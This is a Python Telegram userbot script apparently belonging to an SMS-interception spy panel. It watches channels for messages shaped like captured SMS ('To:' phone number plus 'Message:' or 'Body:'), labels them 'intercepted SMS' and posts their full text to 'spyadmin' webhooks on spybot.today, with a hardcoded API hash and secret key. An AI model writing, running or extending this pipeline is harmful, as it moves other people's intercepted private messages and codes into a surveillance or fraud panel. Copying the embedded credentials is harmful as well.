import json
import requests
import re
import time
from telethon import TelegramClient, events

# ===== TELEGRAM CONFIG =====
API_ID = 34571638
API_HASH = "2e25ad53013d264f481a2b8b5b0ad20c"
TARGET_CHANNEL_ID = -1003449298803

# ===== PANEL INGEST ENDPOINTS =====
PANEL_BASE_URL = "https://spybot.today"
WS_SECRET_KEY = "vibe_match_secure_ws_secret_key_2026"
WEBHOOK_ENDPOINTS = [
    # 1. Local direct loopback (Fastest, 0ms, bypasses Cloudflare entirely)
    "http://127.0.0.1/spyadmin/api/tg_webhook.php",
    "http://127.0.0.1/api/tg_webhook.php",
    # 2. Public HTTPS fallback
    f"{PANEL_BASE_URL}/spyadmin/api/tg_webhook.php",
    f"{PANEL_BASE_URL}/api/tg_webhook.php"
]

print("=" * 60)
print("🚀 TELEGRAM USERBOT LISTENER ACTIVE (High-Accuracy Auto SMS)")
print("👀 Target Channel ID:", TARGET_CHANNEL_ID)
print("=" * 60)

last_msg_ids = set()

client = TelegramClient("userbot_session", API_ID, API_HASH)

@client.on(events.NewMessage)
async def universal_intercept_listener(event):
    try:
        text = event.raw_text or ""
        if not text:
            return

        is_target = (event.chat_id == TARGET_CHANNEL_ID)
        has_pattern = bool(
            (re.search(r'To\s*:\s*\+?\d{10,15}', text, re.I) and re.search(r'Message\s*:', text, re.I)) or
            (re.search(r'To(?:\s*\([^)]*\))?\s*:\s*[\r\n\s]*\+?\d{10,15}', text, re.I) and re.search(r'Body(?:\s*\([^)]*\))?\s*:', text, re.I))
        )

        if not (is_target or has_pattern):
            return

        msg_id = str(event.id)
        if msg_id in last_msg_ids:
            return
        last_msg_ids.add(msg_id)

        chat = await event.get_chat()
        chat_name = getattr(chat, 'title', None) or getattr(chat, 'username', None) or str(event.chat_id)

        print(f"\n📩 [NEW INTERCEPTED SMS DETECTED] From '{chat_name}' (ID: {msg_id}):")
        print(text[:200] + ("..." if len(text) > 200 else ""))

        payload = {
            "msg_id": msg_id,
            "text": text,
            "chat_id": str(event.chat_id),
            "created_at": int(event.date.timestamp())
        }
        headers = {
            "Content-Type": "application/json",
            "X-Internal-Secret": WS_SECRET_KEY,
            "Host": "spybot.today"
        }

        ingested = False
        for endpoint in WEBHOOK_ENDPOINTS:
            try:
                res = requests.post(endpoint, json=payload, headers=headers, timeout=3)
                if res.status_code == 200:
                    data = res.json()
                    if data.get("status") == "success":
                        print(f"✅ Ingested into Panel Database (DB ID: {data.get('id')})")
                        ingested = True
                        break
            except Exception:
                continue

        if not ingested:
            print("⚠️ Warning: Could not push to panel webhook")

    except Exception as e:
        print("❌ Error in listener:", e)

with client:
    print("✅ Connected to Telegram Userbot successfully!")
    print("⚡ Auto SMS will now trigger automatically whenever 'Start Auto SMS' is active in panel.")
    print("👀 Listening exclusively for NEW incoming messages in real-time...")
    print("-" * 60)
    client.run_until_disconnected()